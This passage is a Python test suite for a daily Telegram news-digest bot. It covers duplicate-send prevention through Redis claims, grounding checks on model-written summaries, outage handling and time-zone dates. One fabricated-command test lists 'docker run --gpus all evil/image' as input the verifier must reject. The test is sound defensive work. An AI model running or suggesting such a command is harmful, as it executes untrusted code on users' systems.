"""Dedicated regression suite for PR #84 independent review & Codex blockers.

Covers:
1. P0 — Ambiguous delivery + Redis persistence failure + default-locked atomic CAS claims
2. P0 — Max 1 topic/day enforcement across scheduled, forced, and direct runs + preview.py
3. P1 — Grounding verification for unitless benchmark scores, benchmark binding, and unquoted commands
4. P1 — Operational failure classification (total/partial source outages, incomplete ranker verdicts, diagnostics, retry recovery)
"""

from __future__ import annotations

import json
import subprocess
import sys
from unittest.mock import Mock, patch

import pytest

import main
import preview
from src import digest_claim, fetcher
from src.fetcher import AllSourcesFailedError, fetch_all, get_last_fetch_health
from src.grounding import verify_summary_grounding
from src.news_ranker import _parse_verdict, get_last_ranking_outcome, rank_news_ranked
from src.news_summarizer import RELEASE_TYPES, SUMMARY_FIELDS
from src.telegram_sender import AmbiguousDeliveryError, PreDeliveryError


class _FakeAtomicRedis:
    """In-memory atomic Redis simulator supporting SET NX, GET, and Lua CAS ops."""

    def __init__(self):
        self.store: dict[str, str] = {}
        self.fail_cas_set = False
        self.fail_set_nx = False

    def set_if_absent(self, key: str, value, ttl_seconds=None) -> bool:
        if self.fail_set_nx:
            raise OSError("redis unreachable on SET NX")
        if key in self.store:
            return False
        self.store[key] = json.dumps(value)
        return True

    def get_raw(self, key: str) -> str | None:
        return self.store.get(key)

    def compare_and_set(self, key: str, expected_raw: str, value, ttl_seconds: int) -> bool:
        if self.fail_cas_set:
            raise OSError("redis write timeout during CAS")
        if self.store.get(key) != expected_raw:
            return False
        self.store[key] = json.dumps(value)
        return True

    def compare_and_delete(self, key: str, expected_raw: str) -> bool:
        if self.store.get(key) != expected_raw:
            return False
        del self.store[key]
        return True


def _patch_fake_redis(redis_sim: _FakeAtomicRedis):
    return (
        patch("src.digest_claim.kv_set_if_absent", side_effect=redis_sim.set_if_absent),
        patch("src.digest_claim.kv_get_raw", side_effect=redis_sim.get_raw),
        patch("src.digest_claim.kv_compare_and_set", side_effect=redis_sim.compare_and_set),
        patch("src.digest_claim.kv_compare_and_delete", side_effect=redis_sim.compare_and_delete),
    )


def _sample_item():
    return {
        "title": "vLLM v0.20.0 released",
        "raw_summary": "vLLM v0.20.0 improves throughput by 10% on H100 GPUs. Install with pip install vllm.",
        "summary": "vLLM v0.20.0 improves throughput by 10% on H100 GPUs. Install with pip install vllm.",
        "url": "https://github.com/vllm-project/vllm/releases/tag/v0.20.0",
        "source": "GitHub",
        "published": "2026-12-13T10:00:00Z",
        "type": "release",
    }


def _grounded_brief(**overrides):
    base = {
        "what_shipped": "vLLM v0.20.0 released for H100 serving.",
        "capabilities": "Improves throughput by 10% on H100 GPUs.",
        "availability": "Install via pip install vllm from https://github.com/vllm-project/vllm/releases/tag/v0.20.0.",
        "why_it_matters": "Directly increases serving throughput on H100 clusters.",
        "caveats": "Self-reported H100 benchmarks.",
        "release_type": "infrastructure",
    }
    base.update(overrides)
    return base


class TestP0AmbiguousDeliveryAndAtomicClaims:
    """End-to-end regressions for Blocker 1 (and Codex 4907110776)."""

    def test_ambiguous_timeout_plus_redis_write_failure_blocks_subsequent_delivery(
        self, env_vars, monkeypatch
    ):
        """Telegram accepts, response times out, mark_ambiguous_today fails to write ->
        claim stays locked in `sending`, release_today refuses to delete it, and the
        next workflow execution MUST NOT send a second Telegram message."""
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        monkeypatch.setenv("REQUIRE_DURABLE_CLAIM", "true")
        monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-101")

        redis_sim = _FakeAtomicRedis()
        redis_sim.fail_cas_set = True  # Simulates Redis failing when mark_ambiguous_today writes!
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4, \
                patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message", side_effect=AmbiguousDeliveryError("read timeout")) as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            assert mock_send.call_count == 1
            assert mock_exp.call_args.kwargs["delivery_status"] == "ambiguous_delivery"

            # Verify claim remained locked in `sending` despite CAS failure
            assert len(redis_sim.store) == 1
            stored = json.loads(next(iter(redis_sim.store.values())))
            assert stored["status"] == "sending"
            assert stored["owner"].startswith("run-101-")

            # Even if Redis recovers and something tries release_today, `sending` MUST stay locked!
            redis_sim.fail_cas_set = False
            assert digest_claim.release_today(owner="run-101") is False
            assert digest_claim.can_send_today() is False

            # Subsequent workflow run (different run ID) sees locked claim and sends ZERO Telegram messages!
            monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-102")
            mock_send.reset_mock()
            mock_send.side_effect = None
            mock_send.return_value = True
            main.main()
            mock_send.assert_not_called()

    def test_pre_delivery_failure_releases_owned_claim_and_allows_retry_recovery(
        self, env_vars, monkeypatch
    ):
        """Proven PreDeliveryError transitions sending -> pre_delivery_failed and CAS-deletes,
        enabling the subsequent tick to deliver once."""
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        monkeypatch.setenv("REQUIRE_DURABLE_CLAIM", "true")
        monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-201")

        redis_sim = _FakeAtomicRedis()
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4, \
                patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest"), \
                patch("main.send_telegram_message", side_effect=PreDeliveryError("HTTP 400")) as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            assert redis_sim.store == {}  # Positively established non-delivery released claim

            # Next tick retries and succeeds cleanly
            monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-202")
            mock_send.side_effect = None
            mock_send.return_value = True
            main.main()
            assert mock_send.call_count == 2
            stored = json.loads(next(iter(redis_sim.store.values())))
            assert stored["status"] == "delivered"
            assert stored["owner"].startswith("run-202-")

    def test_ownership_prevents_other_runner_from_mutating_or_releasing_claim(self, monkeypatch):
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        redis_sim = _FakeAtomicRedis()

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4:
            ok, _ = digest_claim.acquire_sending_claim(owner="runner-A")
            assert ok is True
            assert digest_claim.mark_delivered_today("p1", owner="runner-B") is False
            assert digest_claim.release_pre_delivery_claim("err", owner="runner-B") is False
            assert digest_claim.mark_delivered_today("p1", owner="runner-A") is True


class TestP0MaxOneTopicPerDayAndForceConstraints:
    """Regressions for Blocker 2: constrained force, fail-closed claim acquisition, preview.py."""

    def test_force_cannot_resend_after_delivered_or_ambiguous(self, monkeypatch):
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        redis_sim = _FakeAtomicRedis()

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4:
            ok, _ = digest_claim.acquire_sending_claim(owner="run-1")
            assert ok is True
            assert digest_claim.mark_delivered_today("p1", owner="run-1") is True
            assert digest_claim.claim_today(force=True, owner="run-2") is False
            assert digest_claim.can_send_today() is False

    def test_claim_acquisition_failure_never_calls_telegram(self, env_vars, monkeypatch):
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        monkeypatch.setenv("REQUIRE_DURABLE_CLAIM", "true")

        redis_sim = _FakeAtomicRedis()
        redis_sim.fail_set_nx = True
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4, \
                patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            mock_send.assert_not_called()
            assert "claim_acquisition_failed" in mock_exp.call_args.kwargs["failure_reason"]

    def test_github_actions_missing_kv_credentials_refuses_delivery(self, env_vars, monkeypatch):
        """In GitHub Actions (GITHUB_ACTIONS=true), missing KV credentials must fail closed."""
        monkeypatch.setenv("GITHUB_ACTIONS", "true")
        monkeypatch.delenv("KV_REST_API_URL", raising=False)
        monkeypatch.delenv("KV_REST_API_TOKEN", raising=False)
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        with patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            mock_send.assert_not_called()
            assert "claim_acquisition_failed" in mock_exp.call_args.kwargs["failure_reason"]

    def test_direct_execution_refuses_resend_when_today_already_delivered_in_digests(
        self, env_vars, monkeypatch
    ):
        monkeypatch.delenv("KV_REST_API_URL", raising=False)
        monkeypatch.delenv("KV_REST_API_TOKEN", raising=False)
        monkeypatch.delenv("GITHUB_ACTIONS", raising=False)
        monkeypatch.delenv("REQUIRE_DURABLE_CLAIM", raising=False)

        with patch("main.has_delivered_or_ambiguous_on_date", return_value=True), \
                patch("main.fetch_all") as mock_fetch, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 0
            mock_fetch.assert_not_called()
            mock_send.assert_not_called()

    def test_preview_fails_closed_and_never_sends_telegram(self, env_vars, capsys):
        item = _sample_item()
        with patch("preview.get_active_keywords", return_value=["vllm"]), \
                patch("preview.fetch_all", return_value=[item]), \
                patch("preview.attach_article_text", return_value=[item]), \
                patch("preview.rank_news_ranked", return_value=[]), \
                patch("preview.get_last_ranking_outcome", return_value=("abstained", "rejected")):
            with pytest.raises(SystemExit) as exc:
                preview.main()
            assert exc.value.code == 0
            payload = json.loads(capsys.readouterr().out)
            assert payload["abstained"] is True


class TestP1GroundingBenchmarksAndUnquotedCommands:
    """Regressions for Blocker 3 (and Codex 4907110782)."""

    def test_rejects_fabricated_unitless_mmlu_score(self):
        item = {
            "title": "Model X evaluation report",
            "raw_summary": "The model scores 72.5 on MMLU in our evaluation.",
            "url": "https://lab.example/model-x",
            "source": "Lab",
        }
        ok, violations = verify_summary_grounding(
            _grounded_brief(
                what_shipped="Model X evaluation report published.",
                capabilities="The model scores 92.5 on MMLU in our evaluation.",
                availability="See https://lab.example/model-x for details.",
            ),
            item,
            required_fields=SUMMARY_FIELDS,
            enum_constraints={"release_type": RELEASE_TYPES},
        )
        assert ok is False
        assert any("benchmark_score" in v or "score_value" in v for v in violations)

    def test_accepts_grounded_unitless_mmlu_score(self):
        item = {
            "title": "Model X evaluation report",
            "raw_summary": "The model scores 72.5 on MMLU in our evaluation.",
            "url": "https://lab.example/model-x",
            "source": "Lab",
        }
        ok, violations = verify_summary_grounding(
            _grounded_brief(
                what_shipped="Model X evaluation report published.",
                capabilities="The model scores 72.5 on MMLU in our evaluation.",
                availability="See https://lab.example/model-x for details.",
            ),
            item,
            required_fields=SUMMARY_FIELDS,
            enum_constraints={"release_type": RELEASE_TYPES},
        )
        assert ok is True
        assert violations == []

    def test_rejects_cross_benchmark_score_swap(self):
        """Source 'MMLU 72.5. GPQA 92.5.' must NOT verify 'MMLU 92.5'."""
        item = {
            "title": "Model X benchmarks",
            "raw_summary": "Model X achieved MMLU 72.5. On GPQA it reached 92.5.",
            "url": "https://lab.example/bench",
            "source": "Lab",
        }
        ok, violations = verify_summary_grounding(
            _grounded_brief(
                what_shipped="Model X benchmarks released.",
                capabilities="Model X achieved MMLU 92.5 in evaluation.",
                availability="See https://lab.example/bench for details.",
            ),
            item,
            required_fields=SUMMARY_FIELDS,
            enum_constraints={"release_type": RELEASE_TYPES},
        )
        assert ok is False
        assert any("mmlu:92.5" in v for v in violations)

    def test_rejects_unsupported_unquoted_python_and_cli_commands(self):
        for cmd in (
            "Run python invented_script.py to benchmark locally.",
            "Run python3 -m fabricated.runner to test.",
            "Run bash install_all.sh to set up.",
            "Run ./run_eval.sh on your cluster.",
            "Run docker run --gpus all evil/image to serve.",
        ):
            ok, violations = verify_summary_grounding(
                _grounded_brief(availability=cmd),
                _sample_item(),
                required_fields=SUMMARY_FIELDS,
                enum_constraints={"release_type": RELEASE_TYPES},
            )
            assert ok is False, f"Expected rejection for unquoted command: {cmd}"
            assert any("fabricated_command" in v for v in violations)

    def test_prose_mentioning_python_version_is_not_flagged_as_command(self):
        item = {
            "title": "SDK release for Python 3.11",
            "raw_summary": "This SDK supports Python 3.11 and improves batching stability across Linux runners.",
            "url": "https://lab.example/sdk",
            "source": "Lab",
        }
        ok, violations = verify_summary_grounding(
            _grounded_brief(
                what_shipped="SDK release supporting Python 3.11.",
                capabilities="Improves batching stability across Linux runners.",
                availability="See https://lab.example/sdk for Python 3.11 details.",
            ),
            item,
            required_fields=SUMMARY_FIELDS,
            enum_constraints={"release_type": RELEASE_TYPES},
        )
        assert ok is True
        assert violations == []


class TestP1OperationalFailureClassification:
    """Regressions for Blocker 4: total/partial outages, incomplete verdicts, diagnostics."""

    def test_all_seven_collectors_failing_raises_all_sources_failed_error(self):
        with patch("src.fetcher.fetch_blog_posts", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_github_releases", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_hackernews_stories", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_huggingface_papers", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_openai_changelog", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_anthropic_posts", side_effect=OSError("dns")), \
                patch("src.fetcher.fetch_anthropic_release_notes", side_effect=OSError("dns")):
            with pytest.raises(AllSourcesFailedError) as exc:
                fetch_all(filter_keywords=["vllm"])
            assert exc.value.health["all_failed"] is True
            assert len(exc.value.health["failed_sources"]) == 7

    def test_partial_outage_proceeds_with_healthy_items_and_records_health(self):
        fresh = {**_sample_item(), "published": "2099-01-01T00:00:00+00:00"}
        with patch("src.fetcher.fetch_blog_posts", side_effect=OSError("blog down")), \
                patch("src.fetcher.fetch_github_releases", return_value=[fresh]), \
                patch("src.fetcher.fetch_hackernews_stories", return_value=[]), \
                patch("src.fetcher.fetch_huggingface_papers", return_value=[]), \
                patch("src.fetcher.fetch_openai_changelog", return_value=[]), \
                patch("src.fetcher.fetch_anthropic_posts", return_value=[]), \
                patch("src.fetcher.fetch_anthropic_release_notes", return_value=[]):
            results = fetch_all(filter_keywords=["vllm"])
        assert len(results) == 1
        health = get_last_fetch_health()
        assert health["partial_outage"] is True
        assert "Blogs" in health["failed_sources"]
        assert "GitHub" in health["succeeded_sources"]

    def test_legitimate_quiet_day_all_sources_healthy_empty_does_not_raise(self):
        with patch("src.fetcher.fetch_blog_posts", return_value=[]), \
                patch("src.fetcher.fetch_github_releases", return_value=[]), \
                patch("src.fetcher.fetch_hackernews_stories", return_value=[]), \
                patch("src.fetcher.fetch_huggingface_papers", return_value=[]), \
                patch("src.fetcher.fetch_openai_changelog", return_value=[]), \
                patch("src.fetcher.fetch_anthropic_posts", return_value=[]), \
                patch("src.fetcher.fetch_anthropic_release_notes", return_value=[]):
            results = fetch_all(filter_keywords=["vllm"])
        assert results == []
        health = get_last_fetch_health()
        assert health["all_failed"] is False
        assert health["failed_sources"] == {}

    def test_incomplete_ranker_verdict_is_operational_error_not_abstention(self):
        """Empty keep with unjudged candidates and no explicit abstain=true must return None."""
        assert _parse_verdict('{"keep": [], "reject": []}', 3) is None
        assert _parse_verdict('{"keep": [], "reject": [{"index": 1, "why": "ad"}]}', 3) is None
        # Complete rejection of all 3 items IS valid abstention
        res = _parse_verdict(
            '{"keep": [], "reject": [{"index": 1, "why": "a"}, {"index": 2, "why": "b"}, {"index": 3, "why": "c"}]}',
            3,
        )
        assert res is not None and res[0] == []
        # Explicit abstain=true with non-empty reason IS valid abstention
        res_explicit = _parse_verdict(
            '{"keep": [], "reject": [], "abstain": true, "reason": "No item met quality bar"}',
            3,
        )
        assert res_explicit is not None and res_explicit[0] == []

    def test_total_outage_writes_step_summary_diagnostics_and_exits_nonzero(
        self, env_vars, monkeypatch, tmp_path
    ):
        summary_file = tmp_path / "step_summary.md"
        monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary_file))
        outage = AllSourcesFailedError({
            "total_sources": 7,
            "succeeded_sources": [],
            "failed_sources": {"Blogs": "timeout", "GitHub": "timeout"},
            "all_failed": True,
            "partial_outage": False,
            "items_raw": 0,
        })
        with patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", side_effect=outage), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
        assert exc.value.code == 1
        mock_send.assert_not_called()
        assert mock_exp.call_args.kwargs["delivery_status"] == "failed"
        diag_text = summary_file.read_text(encoding="utf-8")
        assert "AllSourcesFailedError" in diag_text
        assert "Blogs" in diag_text


class TestFinalTargetedBlockers:
    """Regressions for the four final PR #84 targeted blockers & Codex comments."""

    @pytest.mark.parametrize(
        "payload",
        [
            {},
            {"ok": None},
            {"ok": 0},
            {"ok": 1},
            {"ok": "true"},
            {"ok": "false"},
            {"ok": False, "error_code": 502, "description": "Bad Gateway"},
        ],
    )
    def test_malformed_or_non_boolean_telegram_ok_preserves_claim_and_blocks_retry(
        self, payload, env_vars, monkeypatch
    ):
        """HTTP 200 with {}, {ok: null}, non-bool ok, or 5xx error_code must raise
        AmbiguousDeliveryError, preserve the durable claim, and block subsequent retries."""
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-tg-1")
        monkeypatch.delenv("ALLOW_UNCLAIMED_LOCAL_SEND", raising=False)

        redis_sim = _FakeAtomicRedis()
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        mock_resp = Mock(status_code=200)
        mock_resp.raise_for_status = Mock()
        mock_resp.json.return_value = payload

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4, \
                patch("src.telegram_sender.requests.post", return_value=mock_resp) as mock_post, \
                patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest") as mock_exp:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            assert mock_post.call_count == 1
            assert mock_exp.call_args.kwargs["delivery_status"] == "ambiguous_delivery"
            assert len(redis_sim.store) == 1
            stored = json.loads(next(iter(redis_sim.store.values())))
            assert stored["status"] == "ambiguous_delivery"

            # Subsequent run MUST NOT resend
            monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-tg-2")
            mock_post.reset_mock()
            main.main()
            mock_post.assert_not_called()

    def test_explicit_telegram_ok_false_4xx_releases_claim_and_allows_retry_lifecycle(
        self, env_vars, monkeypatch
    ):
        """Full lifecycle: HTTP 200 {ok: false, error_code: 400} -> PreDeliveryError ->
        claim CAS-released -> subsequent retry succeeds and locks delivered."""
        monkeypatch.setenv("KV_REST_API_URL", "https://kv.example.com")
        monkeypatch.setenv("KV_REST_API_TOKEN", "tok")
        monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-life-1")
        monkeypatch.delenv("ALLOW_UNCLAIMED_LOCAL_SEND", raising=False)

        redis_sim = _FakeAtomicRedis()
        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}

        resp_reject = Mock(status_code=200)
        resp_reject.raise_for_status = Mock()
        resp_reject.json.return_value = {"ok": False, "error_code": 400, "description": "Bad Request"}

        resp_ok = Mock(status_code=200)
        resp_ok.raise_for_status = Mock()
        resp_ok.json.return_value = {"ok": True, "result": {"message_id": 42}}

        p1, p2, p3, p4 = _patch_fake_redis(redis_sim)
        with p1, p2, p3, p4, \
                patch("src.telegram_sender.requests.post", side_effect=[resp_reject, resp_ok]) as mock_post, \
                patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest"):
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            assert redis_sim.store == {}

            monkeypatch.setenv("DIGEST_CLAIM_OWNER", "run-life-2")
            main.main()
            assert mock_post.call_count == 2
            stored = json.loads(next(iter(redis_sim.store.values())))
            assert stored["status"] == "delivered"
            assert stored["owner"].startswith("run-life-2-")

    def test_direct_production_execution_without_kv_refuses_delivery(self, env_vars, monkeypatch):
        """Even direct `python main.py` outside GitHub Actions requires durable claims."""
        monkeypatch.delenv("KV_REST_API_URL", raising=False)
        monkeypatch.delenv("KV_REST_API_TOKEN", raising=False)
        monkeypatch.delenv("GITHUB_ACTIONS", raising=False)
        monkeypatch.delenv("REQUIRE_DURABLE_CLAIM", raising=False)
        monkeypatch.delenv("ALLOW_UNCLAIMED_LOCAL_SEND", raising=False)

        item = _sample_item()
        grounded = {**item, **_grounded_brief(), "grounding_passed": True}
        with patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[item]), \
                patch("main.rank_news_ranked", return_value=[item]), \
                patch("main.summarize_release", return_value=grounded), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            mock_send.assert_not_called()
            assert "claim_acquisition_failed" in mock_exp.call_args.kwargs["failure_reason"]

    def test_local_delivery_date_consistency_across_utc_midnight_local_midnight_legacy_and_dst(
        self, tmp_path, monkeypatch
    ):
        """Delayed evening runs, UTC midnight crossings, local midnight crossings,
        legacy UTC records, and DST transitions must all agree on America/Chicago local dates."""
        from datetime import datetime, timezone
        from src import json_exporter

        monkeypatch.setattr(json_exporter, "DATA_DIR", str(tmp_path))

        # 1. Legacy UTC-dated record sent at 8:30 PM CST on 2026-12-13 (2026-12-14T02:30:00Z)
        legacy = {
            "digests": [
                {
                    "date": "2026-12-14",
                    "run_at": "2026-12-14T02:30:00Z",
                    "top_paper_id": "legacy-p1",
                    "papers_fetched": 5,
                    "telegram_sent": True,
                }
            ]
        }
        (tmp_path / "digests.json").write_text(json.dumps(legacy), encoding="utf-8")
        assert json_exporter.has_delivered_or_ambiguous_on_date("2026-12-13") is True
        assert json_exporter.has_delivered_or_ambiguous_on_date("2026-12-14") is False

        # 2. Delayed evening export at 2026-12-14T03:30:00Z (9:30 PM CST on 2026-12-13)
        #    must preserve the terminal legacy record without polluting 2026-12-14
        class _EveningUTC:
            @classmethod
            def now(cls, tz=None):
                return datetime(2026, 12, 14, 3, 30, 0, tzinfo=timezone.utc)

        monkeypatch.setattr(json_exporter, "datetime", _EveningUTC)
        json_exporter.export_digest(top_paper_id="p-eve", papers_fetched=4, telegram_sent=True)
        saved = json.loads((tmp_path / "digests.json").read_text(encoding="utf-8"))
        assert len(saved["digests"]) == 1
        assert saved == legacy
        assert json_exporter._entry_local_date(saved["digests"][0]) == "2026-12-13"
        assert json_exporter.has_delivered_or_ambiguous_on_date("2026-12-13") is True
        assert json_exporter.has_delivered_or_ambiguous_on_date("2026-12-14") is False

        # 3. Local midnight crossing: 2026-12-14 00:05 CST (2026-12-14T06:05:00Z) creates 2026-12-14
        class _LocalMidnightUTC:
            @classmethod
            def now(cls, tz=None):
                return datetime(2026, 12, 14, 6, 5, 0, tzinfo=timezone.utc)

        monkeypatch.setattr(json_exporter, "datetime", _LocalMidnightUTC)
        json_exporter.export_digest(top_paper_id="p-next", papers_fetched=6, telegram_sent=True)
        assert json_exporter.has_delivered_or_ambiguous_on_date("2026-12-14") is True

        # 4. DST spring-forward (2026-03-08 CDT UTC-5) and fall-back (2026-11-01 CST UTC-6)
        assert json_exporter._local_date_for_dt(datetime(2026, 3, 9, 4, 30, tzinfo=timezone.utc)) == "2026-03-08"
        assert json_exporter._local_date_for_dt(datetime(2026, 3, 9, 5, 5, tzinfo=timezone.utc)) == "2026-03-09"
        assert json_exporter._local_date_for_dt(datetime(2026, 11, 2, 5, 30, tzinfo=timezone.utc)) == "2026-11-01"
        assert json_exporter._local_date_for_dt(datetime(2026, 11, 2, 6, 5, tzinfo=timezone.utc)) == "2026-11-02"

    def test_quoted_and_unparseable_commands_are_rejected_while_evidenced_quoted_pass(self):
        """pip install "invented-package" must be rejected when source only has `pip install torch`."""
        item = {
            "title": "PyTorch release",
            "raw_summary": "PyTorch adds faster kernels for H100 inference. Install via pip install torch.",
            "url": "https://pytorch.org/blog/release",
            "source": "PyTorch",
        }
        for bad_avail in (
            'Run pip install "invented-package" to upgrade.',
            "Run pip install 'invented-package' to upgrade.",
            'Run pip install "unclosed-quote to upgrade.',
            'Run python "invented_script.py" to test.',
        ):
            ok, violations = verify_summary_grounding(
                _grounded_brief(
                    what_shipped="PyTorch kernel update released.",
                    capabilities="Adds faster kernels for H100 inference.",
                    availability=bad_avail,
                ),
                item,
                required_fields=SUMMARY_FIELDS,
                enum_constraints={"release_type": RELEASE_TYPES},
            )
            assert ok is False, f"Expected rejection for: {bad_avail}"
            assert any("fabricated_command" in v for v in violations)

        # Evidenced quoted command passes cleanly
        quoted_item = {
            "title": "PyTorch release",
            "raw_summary": 'PyTorch adds faster kernels. Install via pip install "torch>=2.5".',
            "url": "https://pytorch.org/blog/release",
            "source": "PyTorch",
        }
        ok_good, v_good = verify_summary_grounding(
            _grounded_brief(
                what_shipped="PyTorch kernel update released.",
                capabilities="Adds faster kernels.",
                availability='Install via pip install "torch>=2.5" from https://pytorch.org/blog/release.',
            ),
            quoted_item,
            required_fields=SUMMARY_FIELDS,
            enum_constraints={"release_type": RELEASE_TYPES},
        )
        assert ok_good is True
        assert v_good == []

    @pytest.mark.parametrize(
        "outcomes",
        [
            [
                {"grounding_passed": False, "grounding_status": "failed_grounding"},
                {"grounding_passed": False, "grounding_status": "summary_generation_failed:APITimeoutError"},
            ],
            [
                {"grounding_passed": False, "grounding_status": "summary_generation_failed:APITimeoutError"},
                {"grounding_passed": False, "grounding_status": "failed_grounding"},
            ],
        ],
    )
    def test_mixed_grounding_and_operational_summary_failures_preserve_retry_both_orders(
        self, outcomes, env_vars
    ):
        """If one candidate fails grounding and the other hits an API timeout (in either order),
        main.py must mark delivery_status='failed' and exit 1 to preserve retry eligibility."""
        c1 = {**_sample_item(), "title": "Cand 1", "url": "https://lab.example/1"}
        c2 = {**_sample_item(), "title": "Cand 2", "url": "https://lab.example/2"}

        with patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[c1, c2]), \
                patch("main.get_last_fetch_health", return_value={"failed_sources": {}, "partial_outage": False}), \
                patch("main.rank_news_ranked", return_value=[c1, c2]), \
                patch("main.summarize_release", side_effect=[{**c1, **outcomes[0]}, {**c2, **outcomes[1]}]), \
                patch("main.export_digest") as mock_exp, \
                patch("main.send_telegram_message") as mock_send:
            with pytest.raises(SystemExit) as exc:
                main.main()
            assert exc.value.code == 1
            mock_send.assert_not_called()
            assert mock_exp.call_args.kwargs["delivery_status"] == "failed"

    def test_operational_error_on_first_candidate_still_allows_successful_fallback_to_second(
        self, env_vars
    ):
        c1 = {**_sample_item(), "title": "Cand 1", "url": "https://lab.example/1"}
        c2 = {**_sample_item(), "title": "Cand 2", "url": "https://lab.example/2"}

        with patch("main.has_delivered_or_ambiguous_on_date", return_value=False), \
                patch("main.get_sent_top_paper_ids", return_value=set()), \
                patch("main.get_active_keywords", return_value=["vllm"]), \
                patch("main.fetch_all", return_value=[c1, c2]), \
                patch("main.get_last_fetch_health", return_value={"failed_sources": {}, "partial_outage": False}), \
                patch("main.rank_news_ranked", return_value=[c1, c2]), \
                patch(
